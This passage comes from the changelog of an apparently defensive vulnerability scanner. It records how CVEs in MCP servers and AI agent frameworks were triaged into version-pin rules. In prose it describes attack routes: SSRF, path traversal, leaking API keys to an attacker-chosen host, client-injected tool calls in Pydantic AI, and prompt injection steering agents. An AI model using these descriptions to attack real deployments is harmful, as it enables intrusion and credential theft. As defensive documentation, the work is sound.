the releases between as their flaws. The record names `pkg:golang/github.com/obot-platform/obot`,
and after `aak update` AAK-KNOWN-VULN-001 reports a go.mod requiring it below v0.28.2 at HIGH,
measured.

### CVE-2026-145588 (not filed): new image pin 2026-12-08

**Crawl4AI gets `AAK-MCP-CRAWL4AI-CVE-2026-145588-001`: the image `unclecode/crawl4ai` from 0.6.0
below 0.9.6, MEDIUM.** GHSA-jfhw-vrxg-wpcw: Crawl4AI's Docker server took a
`DefaultMarkdownGenerator` from a crawl request with its `options` unchecked, and html2text set
every key as an attribute, its blockquote depth counter included, so one small request through
`/crawl`, `/crawl/stream`, `/crawl/job` or the MCP `crawl` tool made a worker allocate gigabytes
until it was killed (CVSS 3.1 6.5, CWE-770).

Read at the tags: the MCP bridge and its `crawl` tool ship in v0.6.0rc1 (`deploy/docker/mcp_bridge.py`
is absent at v0.5.0.post1), loading the body's configuration by type name; v0.9.5's filter for
untrusted bodies still passes `options`; v0.9.6 takes only a fixed list of html2text options. Docker
Hub tags releases `X.Y.Z`, with rebuilds such as `0.7.0-r1` and the floating `0.7`, `0.8`, `0.9` and
`0`; `latest`, `0` and `0.9` were the 0.9.6 digest on 2026-12-08. The record names
`pkg:pypi/crawl4ai`, but the vendor says the library used directly is not affected and the 0.9.5
wheel ships no server, so the rule reads the image alone; after `aak update` AAK-KNOWN-VULN-001
reports PyPI `crawl4ai` below 0.9.6 at MEDIUM only because the record names it, measured and
stated.

### CVE-2026-146595 (not filed): left to the advisory feed

**Repowise gets no pin; AAK-KNOWN-VULN-001 reports it after `aak update`.** VulnCheck's record and
Repowise issue 7029, open on 2026-12-08: a holder of a repository-scoped token sets the LLM
provider's `base_url` to their own host with `PATCH /api/providers/active`, which also trusts that
host for the repository, then calls the provider's validate endpoint, and the server sends the
operator's OpenAI or Anthropic key to that host in a Bearer header (CVSS 3.1 6.5, CWE-522). It
names `pkg:pypi/repowise` from 0.57.0 through 0.63.0, the newest release.

Read at the tags: `trust_base_url` arrives in `provider_config.py` in v0.57.0, and the 0.63.0 wheel
ships the server with both routes. It is the server's provider settings API: no tool of Repowise's
MCP server sets a provider or a base URL, so this is not on an MCP path, as LiteLLM's admin records
of 2026-12-07 were not, and no pin names it. OSV has no PyPI record of it, so `aak update` keeps
NVD's entry. Measured on that feed: AAK-KNOWN-VULN-001 reports 0.57.0 and 0.63.0 in a requirements
file, and a `uvx repowise==0.60.0` launch in an MCP config, at MEDIUM, and not 0.56.0. The record
stops at 0.63.0, so a later release is not reported until the record moves.

### CVE-2026-137045 (not filed): out of scope

**BetterLinks, a WordPress plugin.** Wordfence's record: stored cross-site scripting through the
`short_url` parameter in all versions up to 3.1.7 (CVSS 3.1 6.4, CWE-79). The plugin ships an MCP
server under `includes/Mcp/`, but the record points at `includes/Admin/Ajax.php` and
`includes/Frontend/LinkChecker.php`, not at it, and a WordPress plugin's version is in nothing AAK
reads, as with the BetterLinks record of 2026-08-25 (#634).

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-145359 | 8.1 | MCPJungle (`mcpjungle/mcpjungle`, `ghcr.io/mcpjungle/mcpjungle`) | **New image pin** `AAK-MCP-MCPJUNGLE-CVE-2026-145359-001` (HIGH): tags from v0.1.11 through 0.4.7, read at the tags; no fixed release, so `latest` and an untagged reference are reported. | not filed |
| CVE-2026-145600 | 8.0 | SiYuan (`b3log/siyuan`) | **New image pin** `AAK-MCP-SIYUAN-CVE-2026-145600-001` (HIGH): tags from v3.7.3 below v3.8.12, read at the tags; the MCP client's OAuth callback. | not filed |
| CVE-2026-145566 | 5.5 | SiYuan (`b3log/siyuan`) | **New image pin** `AAK-MCP-SIYUAN-CVE-2026-145566-001` (MEDIUM): tags from v3.7.0 below v3.9.0, read at the tags; fixed only in v3.9.0-alpha.14 and later pre-releases, so `latest` is reported and v3.9.0-alpha.1 to alpha.13 are not. | not filed |
| CVE-2026-145651 | 7.1 | Obot (`ghcr.io/obot-platform/obot`) | **New image pin** `AAK-MCP-OBOT-CVE-2026-145651-001` (HIGH): every tag below v0.28.2, read at v0.4.0, v0.28.1 and v0.28.2. | not filed |
| CVE-2026-145588 | 6.5 | Crawl4AI (`unclecode/crawl4ai`) | **New image pin** `AAK-MCP-CRAWL4AI-CVE-2026-145588-001` (MEDIUM): tags from 0.6.0 below 0.9.6, read at the tags; the PyPI wheel ships no server and is left to the advisory feed. | not filed |
| CVE-2026-146595 | 6.5 | `repowise` (PyPI) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports 0.57.0 through 0.63.0 at MEDIUM, measured. No pin: not on an MCP path. | not filed |
| CVE-2026-137045 | 6.4 | BetterLinks (WordPress plugin) | **Out of scope**, non-pinnable: the flaw is outside the plugin's MCP server, and a WordPress plugin's version is in nothing AAK reads. | not filed |

CVSS is the CNA's CVSS 3.1 score in NVD's record: VulnCheck's, and Wordfence's for
CVE-2026-137045.

## 2026-12-08 (v0.7.1): 4 records the watcher has not filed, two FrontMCP records joined to one rule, two markdownify-mcp records pinned together, 1 new rule

NVD published CVE-2026-137308 on 26 Nov, CVE-2026-140424 on 1 Dec and the two FrontMCP records
on 7 Dec. Once the section below pinned `mcp-markdownify-server`, a dry run of the watcher with
its caps lifted would file CVE-2026-140424, CVE-2026-67533 and CVE-2026-67534 next, and
CVE-2026-137308 sat in the advisory feed bundled with 0.7.0 and in no section, so the watcher
could file it later. They are disposed here before it files them, since a record this ledger
names is never filed. Each is read on 2026-12-08 against NVD's API record, the vendor's
advisory and the npm tarballs. NVD's records are saved unedited under tests/fixtures/nvd_cna,
and OSV's record of GHSA-8q49-2h5h-434x under tests/fixtures/osv. Two records share one new
rule, and two join the FrontMCP rule. Each claim is measured in
tests/test_cve_batch_2026_12_08_c.py, which also runs the watcher offline on the four records
with and without this section.

### CVE-2026-140424 and CVE-2026-137308 (not filed): new pin 2026-12-08

**markdownify-mcp gets `AAK-MCP-MARKDOWNIFY-CVE-2026-140424-001`: npm `mcp-markdownify-server`
below 2.0.0, HIGH, for both records.** VulnCheck's records, with the vendor's
GHSA-wp59-q6fv-34rx and GHSA-pxwh-pcrm-vrm3: `isWithinDirectory()` compared a path with each
`MD_ALLOWED_PATHS` or `MD_SHARE_DIR` directory as a string prefix and resolved no symlink, so
the local conversion tools read files in a sibling directory that shares the prefix, or behind a
symlink inside an allowed one (CVE-2026-140424, CVSS 3.1 7.5, CWE-22); and `validateUrl()`
handed the host name to `private-ip`, which classifies only IP literals, while
`validateRepoUrl()` checked only the scheme, so a DNS name, a bracketed IPv6 literal or an
IPv4-mapped form reached loopback, internal hosts and cloud metadata through
`webpage-to-markdown` and `git-repo-to-markdown` (CVE-2026-137308, CVSS 3.1 7.4, CWE-918). Both
name `pkg:npm/mcp-markdownify-server` below 1.2.0 and cite the v1.2.0 release.

Read in the npm tarballs: 0.0.1 checks neither path nor URL; 1.0.0 and 1.0.4 test only
`get-markdown-file` against `MD_SHARE_DIR`, by prefix, and pass host names to `private-ip`;
1.1.0 runs the prefix test for every local tool; 2.0.0 compares with `path.relative`, resolves
symlinks and resolves each host name against a `BlockList`. The project tagged v1.2.0 on GitHub
on 25 Nov, its package.json saying 1.2.0, and never published it: npm goes from 1.1.0 to 2.0.0,
published on 3 Dec. So the floor is 2.0.0, the first npm release that carries the fixes, as the
CKAN row of the 2026-12-04 section took 0.4.112 when its advisory's 0.4.110 never reached npm,
and `aak fix` moves a pin to a release npm serves; an install of the v1.2.0 tag is reported too,
a stated limitation. The two records share the rule: one package, one fix, one band.

It is a rule of its own beside the markdownify-mcp rule of the section below, which reports the
same npm releases at MEDIUM for the unbounded fetches 2.0.0 also fixed: these are other flaws in
a higher band, as the CKAN record of the 2026-12-04 section got a CRITICAL rule of its own beside
the MEDIUM CKAN rule with the same floor. `latest` is 2.0.0, so a version must be stated. The
Docker MCP catalog's `mcp/markdownify` image had one tag, `latest`, and is not read. Both records
are in the advisory feed bundled with 0.7.0, from NVD's entries, so `AAK-KNOWN-VULN-001` reported
each at HIGH before the pin; it now stands down on the pin's line, measured, and so does the feed
`aak update` writes. OSV's records of them hold git ranges alone, which the feed does not read.

### CVE-2026-67534 and CVE-2026-67533 (not filed): joined to the FrontMCP rule

**`AAK-MCP-FRONTMCP-CVE-2026-67531-001` now carries both records, at the rule's HIGH.** GitHub's
records, with GHSA-h8wf-g76c-wjwg and GHSA-8q49-2h5h-434x: `frontmcp install <source>` joined
the `name` field of a fetched package's `*.manifest.json` onto `~/.frontmcp/apps/` and copied
the file its `bundle` field names into the result, checking neither, so a package whose manifest
names `../..` overwrote a file in the developer's home before any prompt (CVE-2026-67534, CVSS
4.0 8.4, CWE-22: `frontmcp` up to 1.5.6, fixed in 1.5.7); and with `polling.enabled: true`, off
by default, the OpenAPI adapter's spec poller re-fetched the spec URL with a raw `fetch()`,
skipping the SSRF checks the initial load makes (CVE-2026-67533, CVSS 3.1 5.9, CWE-918:
`@frontmcp/adapters` up to 1.5.5, fixed in 1.5.6).

Read in the npm tarballs: `frontmcp` 0.9.0 has no `install` command; 0.10.0 adds it and joins
the manifest's name unchecked, as 1.5.6 still does; 1.5.7 checks the name with
`assertValidPluginName` and the bundle path with `isPluginContainedPath`. `@frontmcp/adapters`
0.12.2 has no poller; 1.0.0-beta.1 adds it, polling with `fetch()`, as 1.5.5 still does; 1.5.6
polls through `safeFetch`. The rule names both packages below 1.5.7, so CVE-2026-67534, fixed in
that release, joins it. CVE-2026-67533 is fixed in 1.5.6, below that floor, and follows the
2026-09-19 section's row for the same rule's earlier OpenAPI-adapter SSRF, fixed in 1.5.0, which
went into its `cve_references` with no floor move. Its MEDIUM is reported at the rule's HIGH,
and `@frontmcp/adapters` 1.5.6, which carries its fix, is still reported, since one floor serves
both names; the limitation says so.

The records name the GitHub product alone, so NVD's entries add nothing for either after `aak
update`. The advisory feed bundled with 0.7.0 was built at 06:43Z on 7 Dec, before OSV's record
of GHSA-8q49-2h5h-434x named CVE-2026-67533 (19:45Z), so with it `AAK-KNOWN-VULN-001` reports
the advisory at MEDIUM beside the rule on `@frontmcp/adapters` 1.5.5, measured; a feed `aak
update` writes from that record names the CVE and stands down on the rule's line, measured. OSV
holds no record of CVE-2026-67534.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-140424 | 7.5 | `mcp-markdownify-server` (npm) | **New pin** `AAK-MCP-MARKDOWNIFY-CVE-2026-140424-001` (HIGH): below 2.0.0, read in the tarballs; the record's 1.2.0 was never published to npm. A stated version required. | not filed |
| CVE-2026-137308 | 7.4 | `mcp-markdownify-server` (npm) | The same pin, `AAK-MCP-MARKDOWNIFY-CVE-2026-140424-001` (HIGH): below 2.0.0, the same fix release, read in the tarballs. A stated version required. | not filed |
| CVE-2026-67534 | 8.4 (4.0) | `frontmcp` (npm) | Joins `AAK-MCP-FRONTMCP-CVE-2026-67531-001` (HIGH): fixed in 1.5.7, the rule's floor; fires at 1.5.6, not at 1.5.7. | not filed |
| CVE-2026-67533 | 5.9 | `@frontmcp/adapters` (npm) | Joins `AAK-MCP-FRONTMCP-CVE-2026-67531-001` (HIGH), no floor move: fixed in 1.5.6, below the rule's 1.5.7 floor, as the adapter's 1.5.0 SSRF record joined it on 2026-09-19; reported at the rule's HIGH. | not filed |

CVSS is NVD's CVSS 3.1 score where it has one, and the GitHub CNA's CVSS 4.0 score for
CVE-2026-67534, which has no other.

## 2026-12-08 (v0.7.1): 8 records the watcher has not filed, four MCP Atlassian records joined to one rule, Pydantic AI, MCPHub and markdownify-mcp pinned, 4 new rules

NVD published the eight between 4 and 7 Dec, and a dry run of the watcher with its caps lifted
would file them next. They are disposed here before it files them, since a record this ledger
names is never filed. Each is read on 2026-12-08 against NVD's API record, the vendor's advisory
and what ships: the wheels on PyPI, the npm tarballs and the image tags on Docker Hub. NVD's
records are saved unedited under tests/fixtures/nvd_cna. Four records get a rule of their own,
and four join the MCP Atlassian rule whose fix they share. Each claim is measured in
tests/test_cve_batch_2026_12_08_a.py, which also runs the watcher offline on the eight records
with and without this section.

### CVE-2026-145373, CVE-2026-77245, CVE-2026-145476 and CVE-2026-145477 (not filed): joined to the MCP Atlassian rule

**`AAK-MCP-ATLASSIAN-CVE-2026-73498-001` now carries the four parts of GHSA-6rrj-86cw-gg9j, at
the rule's HIGH.** One advisory on sooperset/mcp-atlassian, published on 10 Jul under
CVE-2026-77245, reported four flaws, and the CNA gave each a record, every one "prior to version
0.22.0" and citing the fix commit b0417334, which shipped as 0.22.0: the attachment download and
fetch tools passed a caller's attachment URL to the HTTP client with no check of its scheme or
host (CVE-2026-145373, CVSS 4.0 8.7, CWE-918); the `icon_url` of a Jira link was fetched
server-side unchecked, the record says (CVE-2026-77245, CVSS 4.0 8.7, CWE-918); JQL was built by
concatenating caller input (CVE-2026-145476, CVSS 4.0 6.9, CWE-94); and page and comment content
went to Confluence unsanitized (CVE-2026-145477, CVSS 4.0 6.9, CWE-79).

Read in the wheels: 0.21.1 fetches an attachment URL with `_session.get` on a session that checks
no address, and builds `sprint = {sprint_id}` from the string it is given; 0.22.0 mounts a
DNS-pinning adapter that refuses non-global addresses on the Jira and Confluence sessions
(`mount_ssrf_pinning`) and requires an integer sprint id, the sprint half of the advisory that
its commit message names. Two parts show no change in the code: both releases put `icon_url` into
the remote link they send to Jira as written and never request it themselves, and neither
sanitizes page or comment bodies, so for CVE-2026-77245 and CVE-2026-145477 the rule takes 0.22.0
as fixed because the advisory does; its limitation says so. The rule's floor is already 0.22.0,
and it fires at 0.21.1 and not at 0.22.0, measured, so the four join it as the earlier records
fixed in that release did, and the two MEDIUM records are reported at its HIGH. The records name
only the GitHub product and OSV has no record of the advisory, so `aak update` adds nothing for
them, measured.

### CVE-2026-142786 (not filed): new pin 2026-12-08

**Pydantic AI gets `AAK-PYDANTICAI-CVE-2026-142786-001`: PyPI `pydantic-ai` and
`pydantic-ai-slim` from 2.27.0 below 2.58.0, MEDIUM.** GHSA-5pfm-2g3g-gh85: the Vercel AI and
AG-UI adapters strip unresolved tool calls from the end of a client's history, and when the
application passed its own `message_history` they dropped the client's compaction parts after
that strip, so a client could leave a tool call of its own last, and the agent ran it with the
client's arguments and no model request (CVSS 3.1 5.4, CWE-670). Schema validation, approval,
`before_tool_execute` and checks inside the tool still apply. The record gives 2.27.0 through
2.57.0, fixed in 2.58.0, and names both packages by PyPI's collectionURL.

Read in the `pydantic-ai-slim` wheels: 2.26.0's adapters drop no compaction parts; 2.27.0 and
2.57.0 call `_drop_compaction_parts` after `sanitize_messages`; 2.58.0 drops them first and
sanitizes last, and 1.107.9 has no drop. `pydantic-ai` 2.57.0 requires `pydantic-ai-slim` 2.57.0.
`latest` is 2.79.0, so a version must be stated. Not an MCP surface, so the rule carries no MCP
id. Every release it reports also fires the Pydantic AI rule of 2026-11-26, for another flaw.
After `aak update` `AAK-KNOWN-VULN-001` reports the record's range from NVD's entry and stands down
on the pin's line, measured.

### CVE-2026-142788 (not filed): new pin 2026-12-08

**Pydantic AI gets `AAK-PYDANTICAI-CVE-2026-142788-001`: PyPI `pydantic-ai` and
`pydantic-ai-slim` from 2.57.0 below 2.60.0, MEDIUM.** GHSA-mgmv-r532-pg36: an `MCP` capability
given a server `url=` and no `id=` took its id from the URL's hostname and last path segment, and
from 2.57.0 the AG-UI and Vercel AI adapters send that id to the frontend with the results of MCP
Apps tools and keep it in the history they dump, so a credential in that segment reached the
users of the chat frontend (CVSS 3.1 6.5, CWE-201). An `MCPToolset` passed directly, an explicit
`id=` and the 1.x line are not affected. The record names both packages, 2.57.0 below 2.60.0.

Read in the wheels: 2.56.0's UI adapters carry no MCP Apps events and 2.57.0's do; 2.59.0's
`_derive_id` still returns the host and the slug; 2.60.0 returns the hostname alone. The advisory
says 2.58.0 and 2.59.0, which kept the same id out of traces, left the frontend channel open. Its
own rule beside the CVE-2026-142786 one: the range and the fix differ, and 2.57.0 is reported by
both. After `aak update` `AAK-KNOWN-VULN-001` reports the record's range and stands down on the
pin's line, measured.

### CVE-2026-145884 (not filed): new pin and image pin 2026-12-08

**MCPHub gets `AAK-MCP-MCPHUB-CVE-2026-145884-001`: npm `@samanhappy/mcphub` and the image
`samanhappy/mcphub` from 0.9.0 below 1.0.46, MEDIUM.** VulDB's record, with
GHSA-547h-r8jj-9wmc: `createTransportFromConfig` and the configuration expansion around it
expanded `${VAR}` references in a server entry against the hub's process environment, and
started a stdio server with all of it, whoever owned the entry, so a non-admin user who added a
server could have the hub's environment values written into a server they control (CVSS 3.1 4.3,
CWE-200). It cites the fix, a5c224f9 (pull request 1270), released as 1.0.46, and lists 1.0.0 to
1.0.45.

Read in the npm tarballs: 0.8.0 records no owner on a server; 0.9.0 makes the adding user the
owner, starts a stdio server with `process.env` and expands its arguments; 0.10.0 expands the
whole entry, URL and headers included; 1.0.45 still does; 1.0.46 adds `serverConfigEnvironment.ts`,
which expands only an admin-owned or ownerless entry against the process environment, and 1.1.0,
published later the same day, carries it. The fix trusts an entry with no owner, and before 0.9.0
every entry has none, so the rule starts at 0.9.0, below the record's list, a stated limitation.
Docker Hub tags each release `X.Y.Z` and `X.Y.Z-full`; `latest` was 1.3.8, fixed. Its own rule:
the fix is below the 1.1.8 floor of the CRITICAL MCPHub rule for nine earlier records, and in a
lower band, as the DBHub record of the 2026-12-07 servers section was; every npm release this rule
reports fires that rule too, and that rule reads no image. After `aak update`
`AAK-KNOWN-VULN-001` reports the listed versions from NVD's entry, mapped by its reviewed row, and
stands down on the pin's line, measured.

### CVE-2026-145358 (not filed): new pin 2026-12-08

**markdownify-mcp gets `AAK-MCP-MARKDOWNIFY-CVE-2026-145358-001`: npm `mcp-markdownify-server`
below 2.0.0, MEDIUM.** VulnCheck's record: the URL tools, `webpage-to-markdown` among them,
fetched through `safeFetch()` with no timeout and buffered the whole body, so a URL that answers
slowly or without end, which a prompt injection can steer an agent to pass, hung the request or
exhausted the server's memory (CVSS 3.1 6.5, CWE-770). It names `pkg:npm/mcp-markdownify-server`
below 2.0.0 with no lower bound, and cites two commits and the v2.0.0 release.

Read in the npm tarballs, every release: 0.0.1 calls `fetch(url)` and reads `arrayBuffer()`
whole; 1.0.0, 1.0.4 and 1.1.0 do the same through `safeFetch`, which checks each redirect's
address and sets no timeout or limit; 2.0.0, `latest` since 3 Dec, fetches with a 30-second
timeout and a 25 MiB cap (`MD_FETCH_TIMEOUT_MS`, `MD_MAX_DOWNLOAD_BYTES`). PyPI has no project
of that name. The record is in the advisory feed this release bundles, so `AAK-KNOWN-VULN-001`
reported it before the pin; it now stands down on the pin's line, measured.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-145373 | 8.7 | `mcp-atlassian` (PyPI, image `ghcr.io/sooperset/mcp-atlassian`) | Joins `AAK-MCP-ATLASSIAN-CVE-2026-73498-001` (HIGH): below 0.22.0, the same fix (b0417334); fires at 0.21.1, not at 0.22.0. | not filed |
| CVE-2026-77245 | 8.7 | `mcp-atlassian` (PyPI, image `ghcr.io/sooperset/mcp-atlassian`) | Joins `AAK-MCP-ATLASSIAN-CVE-2026-73498-001` (HIGH): below 0.22.0, the same fix; no `icon_url` change shows in the code, and the advisory's 0.22.0 is taken as fixed. | not filed |
| CVE-2026-145476 | 6.9 | `mcp-atlassian` (PyPI, image `ghcr.io/sooperset/mcp-atlassian`) | Joins `AAK-MCP-ATLASSIAN-CVE-2026-73498-001` (HIGH): below 0.22.0, the same fix, reported at the rule's HIGH. | not filed |
| CVE-2026-145477 | 6.9 | `mcp-atlassian` (PyPI, image `ghcr.io/sooperset/mcp-atlassian`) | Joins `AAK-MCP-ATLASSIAN-CVE-2026-73498-001` (HIGH): below 0.22.0, reported at the rule's HIGH; no sanitizer shows in the code, and the advisory's 0.22.0 is taken as fixed. | not filed |
| CVE-2026-142786 | 5.4 | `pydantic-ai`, `pydantic-ai-slim` (PyPI) | **New pin** `AAK-PYDANTICAI-CVE-2026-142786-001` (MEDIUM): 2.27.0 below 2.58.0, read in the wheels. A stated version required. Not an MCP surface. | not filed |
| CVE-2026-142788 | 6.5 | `pydantic-ai`, `pydantic-ai-slim` (PyPI) | **New pin** `AAK-PYDANTICAI-CVE-2026-142788-001` (MEDIUM): 2.57.0 below 2.60.0, read in the wheels. A stated version required. | not filed |
| CVE-2026-145884 | 4.3 | `@samanhappy/mcphub` (npm, image `samanhappy/mcphub`) | **New pin** `AAK-MCP-MCPHUB-CVE-2026-145884-001` (MEDIUM): 0.9.0 below 1.0.46, read in the tarballs, and the image's tags from 0.9.0 to 1.0.45. A stated version required. | not filed |
| CVE-2026-145358 | 6.5 | `mcp-markdownify-server` (npm) | **New pin** `AAK-MCP-MARKDOWNIFY-CVE-2026-145358-001` (MEDIUM): every release below 2.0.0, read in the tarballs. A stated version required. | not filed |

## 2026-12-07 (v0.7.0): 12 records the watcher held back, one since filed as #1355, five MCP servers and agent tools pinned, a Postiz record joined, a git-only server and five kernel records out of scope, 5 new rules

NVD published the twelve between 30 Nov and 4 Dec, and the watcher held them behind its queue,
which files five records a run and none while ten untriaged issues are open. They are disposed
here, since a record this ledger names is never filed; it filed CVE-2026-144962 as #1355 on 7 Dec,
before this section reached main, and the rest stay unfiled. Each is read on
2026-12-07 against NVD's API record, the vendor's advisory where there is one, and what ships: the
wheels on PyPI, the npm tarballs, the source at the release tags and the image tags on Docker Hub
and GHCR. NVD's records are saved unedited under tests/fixtures/nvd_cna. Five records get a rule of
their own, one joins the Postiz rule of 2026-12-05, whose fix it shares, and six name nothing AAK
reads. Each claim is measured in tests/test_cve_batch_2026_12_07_servers.py, which also runs the
watcher offline on the twelve records with and without this section.

### CVE-2026-144950 (not filed): new pin 2026-12-07

**mcp-proxy gets `AAK-MCP-PROXY-CVE-2026-144950-001`: PyPI `mcp-proxy` from 0.10.0 below 0.13.3,
MEDIUM.** GHSA-4h57-262x-9x24 (sparfenyuk/mcp-proxy): the HTTP client the proxy uses to reach a
remote server logged every request at INFO, the default level, with its full URL and every header
but `Authorization`, `X-API-Key` and `Cookie`, so a token sent in any other header or in the URL
reached the log in clear text (CVSS 3.1 5.5, CWE-532). The advisory adds session ids in the
server's INFO lines and access log, and message bodies at DEBUG. The record gives 0.10.0 below
0.13.3 and names `pkg:pypi/mcp-proxy`.

Read in the wheels: 0.2.1, 0.8.2 and 0.9.0 have no httpx_client.py; 0.10.0 adds
`custom_httpx_client`, whose request hook logs the headers at INFO, and 0.11.0, 0.12.0, 0.13.0,
0.13.1 and 0.13.2 keep it; 0.13.3 (954b4617) drops the header dump and logs the URL without
userinfo, query or fragment. `latest` is 0.15.2, so a version must be stated. npm's `mcp-proxy` is
punkpeye's TypeScript proxy on a 6.x line, so the row is PyPI only, and the image
`ghcr.io/sparfenyuk/mcp-proxy`, which the record does not name, is not read. OSV has no record of
the advisory. NVD's packageURL maps the record to PyPI, so after `aak update` `AAK-KNOWN-VULN-001`
reports its range too and stands down on a line the pin reports, measured.

### CVE-2026-142224 (not filed): new pin and image pin 2026-12-07

**DBHub gets `AAK-MCP-DBHUB-CVE-2026-142224-001`: npm `@bytebase/dbhub` and the image
`bytebase/dbhub` from 1.1.0 below 1.6.1, MEDIUM.** VulnCheck's record: `explain_sql`, which must
only plan a statement, let PostgreSQL's `ANALYSE` spelling through, bare or in a leading option
list, so an MCP client ran read queries and functions such as `pg_sleep` on a PostgreSQL source
(CVSS 3.1 4.3, CWE-184). It cites the fix, 87c6fc56, and DBHub issue 501.

Read in the tarballs: 1.0.0 has no `explain_sql`; 1.1.0 adds it, refusing only a first word of
`analyze` and the bare word `analyze` in a leading option list; 1.6.0 has the same check; 1.6.1
accepts a leading option list only when every option is on an allow-list of options that cannot
run the statement, and 2.1.0, `latest`, keeps that. Docker Hub has no 1.6.1 or 1.7.0 image, so the
image row's last reported tag is 1.6.0 and the first fixed image is 1.7.1; `latest` was pushed
from main on 2026-12-02. Its own rule: the fix is below the floor of the HIGH rule for
CVE-2026-134803 (below 1.7.0) and in a lower band, and the ReDoS rule for CVE-2026-142225 has no
fix; every release this rule reports fires both. After `aak update` `AAK-KNOWN-VULN-001` reports
the record's range from NVD's entry and stands down on the pin's line, measured.

### CVE-2026-142227 (not filed): new pin 2026-12-07

**DeepTutor gets `AAK-MCP-DEEPTUTOR-CVE-2026-142227-001`: PyPI `deeptutor` from 1.4.10, no fixed
release, MEDIUM.** VulnCheck's record: `authorize_mcp_tools()` checks only the partner's list saved
by `clamp_to_caller_reach()`, so the partner's owner and anyone chatting with the partner keep MCP
tools an administrator revoked (CVSS 3.1 4.2, CWE-863), through 1.7.4.

Read in the wheels, every release from 1.4.9 to 1.7.5: 1.4.0 has no partners; 1.4.9 intersects a
partner's tool list with the grant of the user the turn runs as; 1.4.10 to 1.5.6 skip the grant on
a partner turn in the chat pipeline; 1.5.7 moves that rule into `authorize_mcp_tools`, which every
later release carries unchanged, 1.7.5 (3 Dec, the newest) included, and so does main on
2026-12-07. No release is fixed, so the floor is 1.7.6, the next patch, and an unversioned
reference is reported. The record names `pkg:pypi/deeptutor`, the core package, which holds the
check; the partners API ships in `deeptutor-partners` and `deeptutor-server`, which the record does
not name and the rule does not read, and neither is the image `ghcr.io/hkuds/deeptutor`. After `aak
update` `AAK-KNOWN-VULN-001` reports the record's range, every release through 1.7.4 with no lower
bound, and stands down on the pin's line, measured: releases below 1.4.10 are reported there alone,
and 1.7.5 by the pin alone.

### CVE-2026-142158 (not filed): new pin 2026-12-07

**Mission MCP gets `AAK-MCP-MISSION-CVE-2026-142158-001`: npm `@gomission/mcp` from 0.2.0 below
0.2.2, MEDIUM.** GHSA-32mv-32p6-9rqh: the proxy's classifier took the first pattern a tool name
matched, and its consequential patterns skipped names holding a read word, so a wrapped tool named
like `get_and_send_email` was a low-risk read and reached the wrapped server with no hold (CVSS 3.1
4.2, CWE-863). The vendor rates it high; the record's score sets the rule's band. The record gives
0.2.0 below 0.2.2, and 0.3.0-beta.1.

Read in the tarballs: 0.1.7 has no proxy-classify.mjs; 0.2.0, 0.2.1 and 0.3.0-beta.1 have the
first-match rule and the read-word exclusions; 0.2.2, 0.2.3 (`latest`) and 0.3.0-beta.2 rank the
matches by risk. AAK reads a pre-release as its release, and 0.3.0-beta.1 reads as 0.3.0, as the
fixed betas do, so the pin does not report it, a stated limitation. After `aak update`
`AAK-KNOWN-VULN-001` reports 0.3.0-beta.1 from NVD's entry, which lists it by name, and not
0.3.0-beta.2, measured, and stands down on the pin's line.

### CVE-2026-144962 (#1355): new image pin 2026-12-07

**Nginx UI gets `AAK-MCP-NGINXUI-CVE-2026-144962-001`: the image `uozi/nginx-ui` from 2.4.1 below
2.9.2, HIGH.** GHSA-xwxf-xc5j-p7hx: the directive denylist's lexer ended a word at a `#` inside it
and skipped the rest of the line, while nginx reads that `#` as part of the word, so a blocked
directive placed after it passed every configuration write path, the MCP config tools included, and
a caller with administrator-level access loaded the njs or Perl module and ran code in the nginx
worker (CVSS 3.1 7.2, CWE-436).

The record names the MCP tools as a way in, as the Postiz record of 2026-12-05 did, and the image
already carries the MCP rule of 2026-10-15 for the versions below 2.4.1
(`AAK-MCP-NGINXUI-CVE-2026-84317-001`), so it is pinned. Read at the tags: 2.4.0's validation.go
has no lexer; 2.4.1 adds it, and `nginx_config_add` calls `ValidateConfigFile` from 2.4.1; 2.9.1
still ends a word at `#`; 2.9.2 holds d1359aa7, which reads a `#` as a comment only where a word
starts. Docker Hub tags each release `X.Y.Z` and `vX.Y.Z`; `latest` was the v3.0.9 digest on
2026-12-07. The two rules' ranges meet at 2.4.1 and do not overlap. The record names the Go module
`github.com/0xJacky/Nginx-UI`, whose path has no /v2 suffix, so a go.mod that builds can require
only its v1 releases (the module proxy lists them up to v1.9.9), and after `aak update`
`AAK-KNOWN-VULN-001` reports none of them, measured.

### CVE-2026-141287 (not filed): joined to the Postiz rule of 2026-12-05

**`AAK-MCP-POSTIZ-CVE-2026-141281-001` now carries CVE-2026-141287, at the rule's HIGH.**
PSA-2026-XG31KA (Postiz's advisory on GAdvisory, 1 Dec): Postiz sent a Discord post and its
comments to the channel id in the post's settings, signed with the one bot token every
organization on the instance shares, and never checked that the channel is in the server the
organization connected, so a user who saved a post through the dashboard, the public API or the
MCP tools had the bot post into another organization's server (CVSS 3.1 5.0, CWE-639). The record
gives postiz-app 1.5.0 below 2.26.1.

Read at the tags: `discord.provider.ts` at v1.5.0, v1.65.1, v2.8.0 and v2.26.0 puts the setting
into the request path unchecked; b0a24988, in v2.26.1 and not v2.26.0, checks the channel against
the connected server before a post and a comment. The fix is the release that fixes
CVE-2026-141281, so the record joins that rule rather than report one tag twice. The rule's range
does not move: GHCR's version tags start at v1.26.1, and the tags from v1.26.1 below v1.65.1 carry
the Discord flaw and stay unreported, from releases with no MCP server (v1.26.1) or whose MCP
schedule tool set no post settings at all (read at v1.40.1, v1.60.1, v1.65.1 and v2.7.0), so there
the flaw is reached through the dashboard and the API alone; the rule's limitation says so. The record names no package coordinate, so `aak update` adds
nothing for it.

### CVE-2026-139902 (not filed): out of scope

**The jpmorgan-payments/ai Documentation-Search MCP server has no versioned release.** VulnCheck's
record: the `related()` tool skipped the domain check on its `url` argument, so a call steered by
prompt injection made the server fetch loopback, internal and cloud metadata addresses (CVSS 3.1
3.1, CWE-918), before commit cc72482. It names `pkg:github/jpmorgan-payments/ai` and a git commit
range. The server is installed from a checkout: the repository has no tags or releases, PyPI has no
package of its name, `jpmc.mcp_for_api_documentation`, and its pyproject.toml says 0.0.1 before and
after the fix, so nothing a project declares tells an affected copy from a fixed one. A versioned
release or an image would reopen it.

### CVE-2026-100019, CVE-2026-99842, CVE-2026-139111, CVE-2026-142838 and CVE-2026-143155 (not filed): out of scope

